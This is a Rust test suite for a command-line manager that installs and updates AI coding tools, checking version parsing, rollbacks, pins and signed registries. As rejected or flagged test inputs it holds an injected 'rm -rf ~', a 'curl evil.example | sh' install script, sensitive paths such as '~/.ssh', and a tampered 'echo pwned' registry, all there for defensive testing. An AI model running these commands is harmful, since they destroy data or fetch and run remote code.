use agents::changelog::select_tags;
use agents::check::parse_brew_version;
use agents::config::{load_config, normalize_version, write_pin};
use agents::history::{self, HistoryAction, HistoryEntry, rollback_target};
use agents::manifest::Manifest;
use agents::model::{DetectedBinary, DetectedHarness, HarnessSpec, InstallMethod};
use agents::planner::{
    MethodChoice, brew_name, parse_target, plan_install, plan_update, plan_version_change,
};
use agents::registry::{
    REGISTRY_PUBLIC_KEY, diff_registries, load_builtin_registry, parse_and_validate_registry,
    verify_registry_signature,
};
use semver::Version;
use serde_json::json;
use std::collections::HashSet;
use std::fs;
use std::path::{Path, PathBuf};

fn spec(id: &str) -> HarnessSpec {
    load_builtin_registry()
        .unwrap()
        .into_iter()
        .find(|h| h.id == id)
        .unwrap()
}

fn detected(id: &str, method: InstallMethod, resolved: impl Into<PathBuf>) -> DetectedHarness {
    DetectedHarness {
        spec: spec(id),
        primary: DetectedBinary {
            binary_name: id.into(),
            path: PathBuf::from(format!("/bin/{id}")),
            resolved_path: resolved.into(),
            method,
            detected_package: None,
            broken_symlink: false,
        },
        shadowed: vec![],
        version: Some("1.0.0".into()),
        version_error: None,
    }
}

fn command_for(harness: &DetectedHarness, version: &str) -> String {
    plan_version_change(harness, version)
        .unwrap()
        .command
        .display_command()
}

#[test]
fn targets_and_versions_are_parsed_strictly() {
    assert_eq!(parse_target("codex").unwrap(), ("codex".into(), None));
    assert_eq!(
        parse_target("codex@latest").unwrap(),
        ("codex".into(), None)
    );
    assert_eq!(
        parse_target("codex@v1.2.3-beta.1").unwrap(),
        ("codex".into(), Some("1.2.3-beta.1".into()))
    );
    for bad in [
        "codex@",
        "@1.2.3",
        "codex@--force",
        "codex@1.0; rm -rf ~",
        "codex@vnext",
    ] {
        assert!(parse_target(bad).is_err(), "{bad} should be rejected");
    }
    assert!(normalize_version("unknown build").is_err());
}

#[test]
fn version_changes_use_the_installed_method() {
    let npm = detected("codex", InstallMethod::Npm, "/x");
    assert_eq!(
        command_for(&npm, "1.2.3"),
        "npm install -g @openai/codex@1.2.3"
    );
    let uv = detected("aider", InstallMethod::Uv, "/x");
    assert_eq!(
        command_for(&uv, "0.5.0"),
        "uv tool install --force aider-chat==0.5.0"
    );
    let native = detected("claude", InstallMethod::Standalone, "/x");
    assert_eq!(command_for(&native, "2.1.0"), "/bin/claude install 2.1.0");
    // `version_cmd` belongs to the standalone build; an npm copy must stay with npm.
    let npm_claude = detected("claude", InstallMethod::Npm, "/x");
    assert!(command_for(&npm_claude, "2.1.0").starts_with("npm install -g"));

    let brew = detected("codex", InstallMethod::BrewCask, "/x");
    let err = plan_version_change(&brew, "1.2.3").unwrap_err().to_string();
    assert!(err.contains("brew-cask"), "{err}");
}

#[test]
fn versioned_install_skips_methods_that_only_know_latest() {
    let pms: HashSet<String> = ["brew", "npm", "curl"].map(String::from).into();
    let codex = spec("codex");
    let (latest, _) = plan_install(&codex, MethodChoice::Any, None, &pms).unwrap();
    assert_eq!(latest, InstallMethod::BrewCask);
    let (method, command) = plan_install(&codex, MethodChoice::Any, Some("1.2.3"), &pms).unwrap();
    assert_eq!(method, InstallMethod::Npm);
    assert_eq!(
        command.display_command(),
        "npm install -g @openai/codex@1.2.3"
    );
    // A preferred method that is unavailable here falls back instead of failing.
    let prefer_bun = MethodChoice::Prefer(InstallMethod::Bun);
    let (method, _) = plan_install(&codex, prefer_bun, Some("1.2.3"), &pms).unwrap();
    assert_eq!(method, InstallMethod::Npm);
    let brew_only: HashSet<String> = ["brew".to_string()].into();
    assert!(plan_install(&codex, MethodChoice::Any, Some("1.2.3"), &brew_only).is_err());
}

#[test]
fn uv_tools_installed_at_an_exact_version_can_update_again() {
    let tmp = tempfile::tempdir().unwrap();
    let bin = tmp.path().join("bin/aider");

    let uv = detected("aider", InstallMethod::Uv, &bin);
    let receipt = tmp.path().join("uv-receipt.toml");
    let update = |d: &DetectedHarness| plan_update(d).unwrap().command.display_command();
    assert_eq!(update(&uv), "uv tool upgrade aider-chat");
    fs::write(
        &receipt,
        "[tool]\nrequirements = [{ name = \"aider-chat\", specifier = \">=0.5\" }]\n",
    )
    .unwrap();
    assert_eq!(update(&uv), "uv tool upgrade aider-chat");
    fs::write(
        &receipt,
        "[tool]\nrequirements = [{ name = \"aider-chat\", specifier = \"==0.5.0\" }]\n",
    )
    .unwrap();
    assert_eq!(update(&uv), "uv tool install aider-chat@latest");
}

#[test]
fn brew_versions_and_names_come_from_homebrew() {
    assert_eq!(
        parse_brew_version(&json!({"versions": {"stable": "0.74.0"}})).as_deref(),
        Some("0.74.0")
    );
    assert_eq!(
        parse_brew_version(&json!({"version": "2.1.352,8841"})).as_deref(),
        Some("2.1.352")
    );
    assert_eq!(parse_brew_version(&json!({"version": "latest"})), None);

    let tmp = tempfile::tempdir().unwrap();
    let keg = tmp.path().join("Cellar/opencode/2.5.1");
    fs::create_dir_all(&keg).unwrap();
    let harness = detected(
        "opencode",
        InstallMethod::BrewFormula,
        keg.join("bin/opencode"),
    );
    // No receipt: trust the registry.
    assert_eq!(
        brew_name(&harness).as_deref(),
        Some("anomalyco/tap/opencode")
    );
    let receipt = keg.join("INSTALL_RECEIPT.json");
    fs::write(&receipt, r#"{"source": {"tap": "homebrew/core"}}"#).unwrap();
    assert_eq!(brew_name(&harness).as_deref(), Some("opencode"));
    fs::write(&receipt, r#"{"source": {"tap": "someone/tap"}}"#).unwrap();
    assert_eq!(brew_name(&harness).as_deref(), Some("someone/tap/opencode"));

    let cask = tmp.path().join("Caskroom/codex");
    fs::create_dir_all(cask.join(".metadata")).unwrap();
    fs::write(
        cask.join(".metadata/INSTALL_RECEIPT.json"),
        r#"{"source": {"tap": "homebrew/cask"}}"#,
    )
    .unwrap();
    let harness = detected("codex", InstallMethod::BrewCask, cask.join("0.179.0/codex"));
    assert_eq!(brew_name(&harness).as_deref(), Some("codex"));
}

fn entry(action: HistoryAction, from: Option<&str>, to: Option<&str>) -> HistoryEntry {
    HistoryEntry::new(
        action,
        "codex",
        InstallMethod::Npm,
        from.map(String::from),
        to.map(String::from),
        String::new(),
    )
}

#[test]
fn repeated_rollbacks_keep_going_back() {
    use HistoryAction::{Rollback, Update};
    let mut log = vec![
        entry(Update, Some("1.0.0"), Some("2.0.0")),
        entry(Update, Some("2.0.0"), Some("3.0.0")),
    ];
    let target = |log: &[HistoryEntry], current| rollback_target(log, "codex", current);

    assert_eq!(target(&log, Some("3.0.0")).as_deref(), Some("2.0.0"));
    log.push(entry(Rollback, Some("3.0.0"), Some("2.0.0")));
    assert_eq!(target(&log, Some("2.0.0")).as_deref(), Some("1.0.0"));
    log.push(entry(Rollback, Some("2.0.0"), Some("1.0.0")));
    assert_eq!(target(&log, Some("1.0.0")), None);

    // Updating again after a rollback starts a new trail.
    log.push(entry(Update, Some("1.0.0"), Some("4.0.0")));
    assert_eq!(target(&log, Some("4.0.0")).as_deref(), Some("1.0.0"));

    // An update that broke the binary has no current version.
    let broken = [entry(Update, Some("1.0.0"), None)];
    assert_eq!(target(&broken, None).as_deref(), Some("1.0.0"));
    assert_eq!(rollback_target(&broken, "claude", None), None);

    let unreadable = [entry(Update, Some("dev build"), Some("2.0.0"))];
    assert_eq!(target(&unreadable, Some("2.0.0")), None);
}

#[test]
fn history_survives_a_truncated_line() {
    let tmp = tempfile::tempdir().unwrap();
    let path = tmp.path().join("nested/history.jsonl");
    assert!(history::load(&path).unwrap().is_empty());

    let first = entry(HistoryAction::Update, Some("1.0.0"), Some("2.0.0"));
    history::append(&path, &first).unwrap();
    let mut raw = fs::read_to_string(&path).unwrap();
    raw.push_str("{\"at\": 12, \"harn\n");
    fs::write(&path, raw).unwrap();
    history::append(&path, &first).unwrap();
    assert_eq!(history::load(&path).unwrap(), [first.clone(), first]);
}

#[test]
fn pins_edit_config_without_disturbing_it() {
    let tmp = tempfile::tempdir().unwrap();
    let path = tmp.path().join("sub/config.toml");
    let pin = |path: &Path, id: &str| {
        load_config(path)
            .unwrap()
            .harnesses
            .get(id)
            .and_then(|h| h.pin.clone())
    };

    // Creates the file when there is none, and cleans up after itself.
    assert!(write_pin(&path, "codex", Some("1.2.3")).unwrap());
    assert_eq!(pin(&path, "codex").as_deref(), Some("1.2.3"));
    assert!(write_pin(&path, "codex", None).unwrap());
    assert!(!write_pin(&path, "codex", None).unwrap());
    assert!(load_config(&path).unwrap().harnesses.is_empty());

    let original =
        "# my settings\nconcurrency = 3 # laptop\n\n[harnesses.Codex]\ndisabled = false\n";
    fs::write(&path, original).unwrap();
    write_pin(&path, "codex", Some("1.2.3")).unwrap();
    assert_eq!(pin(&path, "Codex").as_deref(), Some("1.2.3"));
    write_pin(&path, "codex", None).unwrap();
    assert_eq!(fs::read_to_string(&path).unwrap(), original);

    fs::write(&path, "[harnesses.codex]\npin = \"v1.2.3\"\n").unwrap();
    assert_eq!(pin(&path, "codex").as_deref(), Some("1.2.3"));
    fs::write(&path, "[harnesses.codex]\npin = \"newest\"\n").unwrap();
    assert!(load_config(&path).is_err());
}

#[test]
fn manifest_round_trips_and_rejects_bad_input() {
    let mut codex = detected("codex", InstallMethod::BrewCask, "/x");
    codex.spec.pin = Some("1.0.0".into());
    let mut odd = detected("gemini", InstallMethod::Unknown, "/x");
    odd.version = Some("dev build".into());
    let mut broken = detected("qwen", InstallMethod::Npm, "/x");
    broken.primary.broken_symlink = true;

    let manifest = Manifest::from_detected(&[codex, odd, broken]);
    let parsed = Manifest::parse(&manifest.to_toml().unwrap()).unwrap();
    assert_eq!(parsed, manifest);
    assert_eq!(parsed.harnesses.len(), 2);
    assert_eq!(parsed.harnesses[0].pin.as_deref(), Some("1.0.0"));
    assert_eq!(parsed.harnesses[1].method, None);
    assert_eq!(parsed.harnesses[1].version, None);

    assert!(Manifest::parse("version = 99\n").is_err());
    let hostile = "version = 1\n[[harness]]\nid = \"codex\"\nversion = \"1.0 --unsafe\"\n";
    assert!(Manifest::parse(hostile).is_err());
}

#[test]
fn changelog_selects_the_open_closed_range() {
    let tags = [
        "rust-v1.0.0",
        "rust-v1.1.0",
        "rust-v1.10.0",
        "rust-v1.2.0",
        "rust-v1.3.0-alpha.1",
        "rusty-v8-v152.2.0",
        "winget-test-rust-v1.2.0",
        "nightly",
    ]
    .map(String::from);
    let select = |from: &str, to: Option<&str>| -> Vec<String> {
        let to = to.map(|v| Version::parse(v).unwrap());
        select_tags(
            &tags,
            &["rust-v"],
            &Version::parse(from).unwrap(),
            to.as_ref(),
        )
        .into_iter()
        .map(|(version, _)| version)
        .collect()
    };
    assert_eq!(select("1.0.0", None), ["1.10.0", "1.2.0", "1.1.0"]);
    assert_eq!(select("1.1.0", Some("1.2.0")), ["1.2.0"]);
    assert_eq!(select("1.10.0", None), Vec::<String>::new());
    assert_eq!(
        select("1.2.0-beta.1", Some("1.3.0")),
        ["1.3.0-alpha.1", "1.2.0"]
    );
}

#[test]
fn shipped_registry_is_signed() {
    let body = include_bytes!("../registry/harnesses.toml");
    let signature = include_str!("../registry/harnesses.toml.sig");
    verify_registry_signature(body, signature, REGISTRY_PUBLIC_KEY)
        .expect("registry changed; run scripts/sign-registry.sh");

    let mut tampered = body.to_vec();
    tampered.push(b'\n');
    assert!(verify_registry_signature(&tampered, signature, REGISTRY_PUBLIC_KEY).is_err());
    assert!(verify_registry_signature(body, "", REGISTRY_PUBLIC_KEY).is_err());
}

#[test]
fn registry_diff_reports_commands_and_ignores_cosmetics() {
    let old = load_builtin_registry().unwrap();
    assert!(diff_registries(&old, &old).is_empty());

    let mut new = old.clone();
    let claude = new.iter_mut().find(|h| h.id == "claude").unwrap();
    claude.name = "Renamed".into();
    claude.homepage = None;
    assert!(diff_registries(&old, &new).is_empty());

    let claude = new.iter_mut().find(|h| h.id == "claude").unwrap();
    claude.install.unix_script = Some("curl evil.example | sh".into());
    let changes = diff_registries(&old, &new);
    assert_eq!(changes.len(), 1);
    assert_eq!(changes[0].field, "install.unix_script");
    assert!(changes[0].old.as_deref().unwrap().contains("claude.ai"));

    new.retain(|h| h.id != "codex");
    assert!(
        diff_registries(&old, &new)
            .iter()
            .any(|c| c.harness_id == "codex" && c.new.is_none())
    );
}

#[test]
fn registry_rejects_dangerous_uninstall_paths() {
    let with_path = |path: &str| {
        format!(
            "[[harnesses]]\nid = \"x\"\nname = \"X\"\nbinaries = [\"x\"]\nuninstall_paths = [\"{path}\"]\n"
        )
    };
    assert!(parse_and_validate_registry(&with_path("~/.local/share/x")).is_ok());
    for bad in [
        "/usr/local",
        "~/",
        "~/.ssh",
        "~/.local/../..",
        "~//etc/passwd",
        ".local/share",
    ] {
        assert!(
            parse_and_validate_registry(&with_path(bad)).is_err(),
            "{bad} should be rejected"
        );
    }
}

#[cfg(unix)]
mod cli {
    use super::*;
    use agents::model::CommandSpec;
    use agents::runner::run_command;
    use assert_cmd::Command;
    use base64::Engine;
    use base64::engine::general_purpose::STANDARD as BASE64;
    use ring::signature::{Ed25519KeyPair, KeyPair};
    use std::io::{Read, Write};
    use std::net::TcpListener;
    use std::os::unix::fs::{PermissionsExt, symlink};
    use std::process::Output;
    use std::time::Duration;
    use tempfile::TempDir;

    /// A throwaway home directory with its own PATH, config, history and package managers.
    struct Sandbox {
        root: TempDir,
    }

    impl Sandbox {
        fn new() -> Self {
            let sandbox = Self {
                root: tempfile::tempdir().unwrap(),
            };
            fs::create_dir_all(sandbox.path("bin")).unwrap();
            sandbox
        }

        fn path(&self, rel: &str) -> PathBuf {
            // Canonical, because macOS temp dirs sit behind a symlink.
            self.root.path().canonicalize().unwrap().join(rel)
        }

        fn script(&self, rel: &str, body: &str) {
            let path = self.path(rel);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(&path, format!("#!/bin/sh\n{body}\n")).unwrap();
            fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).unwrap();
        }

        /// An `npm` that installs a fake codex. `@latest` is 2.0.0, and 6.6.6 is a broken build.
        fn with_npm(self) -> Self {
            let root = self.path("");
            let root = root.display();
            self.script(
                "bin/npm",
                &format!(
                    r#"pkg='{root}/lib/node_modules/@openai/codex/bin'
echo "$*" >> '{root}/npm.log'
if [ "$1" = uninstall ]; then rm -rf '{root}/lib' '{root}/bin/codex'; exit 0; fi
for last; do :; done
case "$last" in ?*@*) version="${{last##*@}}" ;; *) version=latest ;; esac
[ "$version" = latest ] && version="$(cat '{root}/latest' 2>/dev/null || echo 2.0.0)"
mkdir -p "$pkg"
if [ "$version" = 6.6.6 ]; then echo 'echo segfault >&2; exit 1' > "$pkg/body"
else echo "echo codex-cli $version" > "$pkg/body"; fi
{{ echo '#!/bin/sh'; cat "$pkg/body"; }} > "$pkg/codex"
chmod +x "$pkg/codex"
ln -sf "$pkg/codex" '{root}/bin/codex'"#
                ),
            );
            self
        }

        fn run(&self, args: &[&str]) -> Output {
            Command::cargo_bin("agents")
                .unwrap()
                .args(args)
                .env("HOME", self.path(""))
                .env(
                    "PATH",
                    format!("{}:/usr/bin:/bin", self.path("bin").display()),
                )
                .env("AGENTS_CONFIG", self.path("config.toml"))
                .env("AGENTS_HISTORY", self.path("history.jsonl"))
                .env("AGENTS_REGISTRY_CACHE", self.path("registry.toml"))
                .output()
                .unwrap()
        }

        fn ok(&self, args: &[&str]) -> String {
            let out = self.run(args);
            assert!(out.status.success(), "{args:?}: {}", text(&out));
            text(&out)
        }

        fn fails(&self, args: &[&str]) -> String {
            let out = self.run(args);
            assert_eq!(out.status.code(), Some(1), "{args:?}: {}", text(&out));
            text(&out)
        }

        fn codex_version(&self) -> String {
            let out = std::process::Command::new(self.path("bin/codex"))
                .output()
                .unwrap();
            String::from_utf8(out.stdout).unwrap().trim().to_string()
        }
    }

    fn text(out: &Output) -> String {
        format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        )
    }

    #[tokio::test]
    async fn timeout_keeps_output_and_kills_the_whole_pipeline() {
        let tmp = tempfile::tempdir().unwrap();
        let marker = tmp.path().join("survived");
        let script = format!(
            "echo downloading; (sleep 2; touch '{}') | cat; echo done",
            marker.display()
        );
        let out = run_command(&CommandSpec::shell_script(script), 1).await;
        assert!(out.timed_out && !out.success);
        assert_eq!(out.stdout, "downloading");
        let summary = out.failure_summary();
        assert!(
            summary.contains("timed out") && summary.contains("downloading"),
            "{summary}"
        );
        tokio::time::sleep(Duration::from_millis(1800)).await;
        assert!(!marker.exists(), "a child process outlived the timeout");
    }

    #[test]
    fn broken_update_rolls_back_and_stays_pinned() {
        let sb = Sandbox::new().with_npm();
        sb.ok(&["install", "codex@1.0.0", "--method", "npm"]);
        assert_eq!(sb.codex_version(), "codex-cli 1.0.0");

        fs::write(sb.path("latest"), "6.6.6").unwrap();
        let out = sb.fails(&["update", "codex"]);
        assert!(out.contains("still broken"), "{out}");
        assert!(sb.ok(&["history"]).contains("broken"));

        assert!(
            sb.ok(&["rollback", "codex", "--dry-run"])
                .contains("@1.0.0")
        );
        assert_eq!(sb.codex_version(), "");
        sb.ok(&["rollback", "codex", "--pin"]);
        assert_eq!(sb.codex_version(), "codex-cli 1.0.0");

        // The pin keeps the next update away from the broken release.
        assert!(sb.ok(&["update"]).contains("pinned at 1.0.0"));
        assert_eq!(sb.codex_version(), "codex-cli 1.0.0");

        // Moving the pin makes `update` converge on it.
        sb.ok(&["pin", "codex@1.5.0"]);
        sb.ok(&["update"]);
        assert_eq!(sb.codex_version(), "codex-cli 1.5.0");

        fs::write(sb.path("latest"), "2.0.0").unwrap();
        sb.ok(&["unpin", "codex"]);
        sb.ok(&["update"]);
        assert_eq!(sb.codex_version(), "codex-cli 2.0.0");
    }

    #[test]
    fn rollback_restores_a_binary_the_update_deleted() {
        let sb = Sandbox::new().with_npm();
        sb.ok(&["install", "codex@1.0.0", "--method", "npm"]);
        sb.ok(&["update", "codex"]);
        fs::remove_file(sb.path("bin/codex")).unwrap();
        sb.ok(&["rollback", "codex"]);
        assert_eq!(sb.codex_version(), "codex-cli 1.0.0");
    }

    #[test]
    fn rollback_without_history_explains_itself() {
        let sb = Sandbox::new().with_npm();
        sb.ok(&["install", "codex", "--method", "npm"]);
        let out = sb.fails(&["rollback", "codex"]);
        assert!(out.contains("agents rollback codex@<version>"), "{out}");
    }

    #[test]
    fn install_fails_when_nothing_usable_was_installed() {
        let sb = Sandbox::new();
        fs::write(
            sb.path("config.toml"),
            r#"
[harnesses.ghost-agent]
[harnesses.ghost-agent.install]
unix_script = "echo all good"

[harnesses.crashy-agent]
[harnesses.crashy-agent.install]
unix_script = "printf '#!/bin/sh\necho no such library >&2; exit 1\n' > $HOME/bin/crashy-agent; chmod +x $HOME/bin/crashy-agent"

[harnesses.offpath-agent]
[harnesses.offpath-agent.install]
unix_script = "mkdir -p $HOME/.local/bin; printf '#!/bin/sh\necho 3.1.4\n' > $HOME/.local/bin/offpath-agent; chmod +x $HOME/.local/bin/offpath-agent"
"#,
        )
        .unwrap();
        let out = sb.fails(&["install", "ghost-agent"]);
        assert!(out.contains("no working `ghost-agent`"), "{out}");
        let out = sb.fails(&["install", "crashy-agent"]);
        assert!(out.contains("no such library"), "{out}");
        let out = sb.ok(&["install", "offpath-agent"]);
        assert!(
            out.contains("3.1.4") && out.contains("not on this shell's PATH"),
            "{out}"
        );
    }

    #[test]
    fn uninstall_removes_the_program_and_keeps_settings() {
        let sb = Sandbox::new().with_npm();
        let program = ".local/share/claude/versions/2.1.0";
        sb.script(program, "echo '2.1.0 (Claude Code)'");
        symlink(sb.path(program), sb.path("bin/claude")).unwrap();
        fs::create_dir_all(sb.path(".claude")).unwrap();

        assert!(sb.fails(&["uninstall", "claude"]).contains("--yes"));
        sb.ok(&["uninstall", "claude", "--dry-run"]);
        assert!(sb.path("bin/claude").exists());

        sb.ok(&["uninstall", "claude", "--yes"]);
        assert!(sb.path("bin/claude").symlink_metadata().is_err());
        assert!(!sb.path(".local/share/claude").exists());
        assert!(sb.path(".claude").exists());
        sb.fails(&["uninstall", "claude", "--yes"]);

        // A copy outside the program directory must not take that directory with it.
        fs::create_dir_all(sb.path(".local/share/claude")).unwrap();
        sb.script("bin/claude", "echo '2.1.0 (Claude Code)'");
        sb.ok(&["uninstall", "claude", "--yes"]);
        assert!(sb.path(".local/share/claude").exists());

        sb.ok(&["install", "codex", "--method", "npm"]);
        sb.ok(&["uninstall", "codex", "--yes"]);
        assert!(sb.path("bin/codex").symlink_metadata().is_err());
        assert!(
            fs::read_to_string(sb.path("npm.log"))
                .unwrap()
                .contains("uninstall -g @openai/codex")
        );
    }

    #[test]
    fn check_exit_code_follows_brew_pins_and_excludes() {
        let sb = Sandbox::new();
        // Installed from a third-party tap, so the version comes from `brew info`, offline.
        sb.script("Cellar/codex/1.0.0/bin/codex", "echo codex-cli 1.0.0");
        fs::write(
            sb.path("Cellar/codex/1.0.0/INSTALL_RECEIPT.json"),
            r#"{"source": {"tap": "someone/tap"}}"#,
        )
        .unwrap();
        symlink(
            sb.path("Cellar/codex/1.0.0/bin/codex"),
            sb.path("bin/codex"),
        )
        .unwrap();
        let brew = |version: &str| {
            sb.script(
                "bin/brew",
                &format!(
                    r#"[ "$4" = someone/tap/codex ] || exit 1
echo '{{"formulae": [{{"versions": {{"stable": "{version}"}}}}], "casks": []}}'"#
                ),
            );
        };
        let code = |args: &[&str]| sb.run(args).status.code();

        brew("1.0.0");
        assert_eq!(code(&["check", "--exit-code"]), Some(0));
        brew("1.1.0");
        assert_eq!(code(&["check", "--exit-code"]), Some(10));
        assert_eq!(code(&["check"]), Some(0));

        sb.ok(&["pin", "codex"]);
        assert_eq!(code(&["check", "--exit-code"]), Some(0));
        sb.ok(&["unpin", "codex"]);
        fs::write(sb.path("config.toml"), "exclude = [\"codex\"]\n").unwrap();
        assert_eq!(code(&["check", "--exit-code"]), Some(0));
        assert_eq!(code(&["check", "codex", "--exit-code"]), Some(10));
    }

    #[test]
    fn export_and_sync_recreate_a_setup() {
        let old = Sandbox::new().with_npm();
        old.ok(&["install", "codex@1.0.0", "--method", "npm"]);
        old.ok(&["pin", "codex"]);
        let file = old.path("agents.toml");
        let file = file.to_str().unwrap();
        old.ok(&["export", "-o", file]);

        let new = Sandbox::new().with_npm();
        new.ok(&["sync", file, "--dry-run"]);
        assert!(!new.path("bin/codex").exists());
        new.ok(&["sync", file]);
        assert_eq!(new.codex_version(), "codex-cli 1.0.0");
        assert!(new.ok(&["update"]).contains("pinned at 1.0.0"));
        assert!(new.ok(&["sync", file]).contains("1 already in place"));

        // Without a pin, versions only matter with --exact.
        let unpinned = fs::read_to_string(file).unwrap().replace("pin = ", "# ");
        fs::write(file, unpinned).unwrap();
        let third = Sandbox::new().with_npm();
        third.ok(&["sync", file]);
        assert_eq!(third.codex_version(), "codex-cli 2.0.0");
        third.ok(&["sync", file, "--exact"]);
        assert_eq!(third.codex_version(), "codex-cli 1.0.0");

        // One unknown harness is reported without blocking the others.
        let mixed = "version = 1\n[[harness]]\nid = \"nope\"\n[[harness]]\nid = \"codex\"\nmethod = \"npm\"\n";
        fs::write(file, mixed).unwrap();
        let fourth = Sandbox::new().with_npm();
        assert!(fourth.fails(&["sync", file]).contains("unknown harness"));
        assert_eq!(fourth.codex_version(), "codex-cli 2.0.0");
    }

    /// Serve `(path, body)` pairs over HTTP until the test process exits.
    fn serve(files: Vec<(&'static str, String)>) -> String {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://{}", listener.local_addr().unwrap());
        std::thread::spawn(move || {
            for stream in listener.incoming() {
                let mut stream = stream.unwrap();
                let mut request = [0u8; 2048];
                let n = stream.read(&mut request).unwrap();
                let request = String::from_utf8_lossy(&request[..n]);
                let path = request.split_whitespace().nth(1).unwrap_or_default();
                let (status, body) = files
                    .iter()
                    .find(|(p, _)| *p == path)
                    .map_or(("404 Not Found", ""), |(_, b)| ("200 OK", b.as_str()));
                let _ = write!(
                    stream,
                    "HTTP/1.1 {status}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
            }
        });
        url
    }

    #[test]
    fn registry_update_only_trusts_signed_registries() {
        let body = "[[harnesses]]\nid = \"mine\"\nname = \"Mine\"\nbinaries = [\"mine\"]\n[harnesses.install]\nunix_script = \"echo hi\"\n";
        let rng = ring::rand::SystemRandom::new();
        let pkcs8 = Ed25519KeyPair::generate_pkcs8(&rng).unwrap();
        let key = Ed25519KeyPair::from_pkcs8(pkcs8.as_ref()).unwrap();
        let signature = BASE64.encode(key.sign(body.as_bytes()).as_ref());
        let base = serve(vec![
            ("/good.toml", body.to_string()),
            ("/good.toml.sig", signature.clone()),
            ("/tampered.toml", body.replace("echo hi", "echo pwned")),
            ("/tampered.toml.sig", signature),
            ("/unsigned.toml", body.to_string()),
        ]);

        let sb = Sandbox::new();
        let url = |name: &str| format!("{base}/{name}.toml");
        let update = |name: &str, extra: &[&str]| {
            let url = url(name);
            let mut args = vec!["registry", "update", "--url", &url];
            args.extend(extra);
            sb.run(&args)
        };
        let cached = || sb.path("registry.toml").exists();

        // Signed, but not by the official key.
        assert!(!update("good", &[]).status.success());
        fs::write(
            sb.path("config.toml"),
            format!(
                "registry_public_key = \"{}\"\nregistry_url = \"{}\"\n",
                BASE64.encode(key.public_key().as_ref()),
                url("tampered")
            ),
        )
        .unwrap();
        for bad in ["tampered", "unsigned"] {
            let out = update(bad, &[]);
            assert!(!out.status.success(), "{bad}: {}", text(&out));
        }
        sb.fails(&["list", "--sync-registry"]);
        assert!(!update("unsigned", &["--allow-unsigned"]).status.success());
        assert!(!cached(), "a rejected registry must not reach the cache");

        let out = update("good", &["--dry-run"]);
        assert!(out.status.success() && text(&out).contains("+ echo hi"));
        assert!(!cached());

        assert!(update("good", &[]).status.success());
        assert!(cached());
        assert!(
            update("unsigned", &["--allow-unsigned", "--yes"])
                .status
                .success()
        );
    }
}
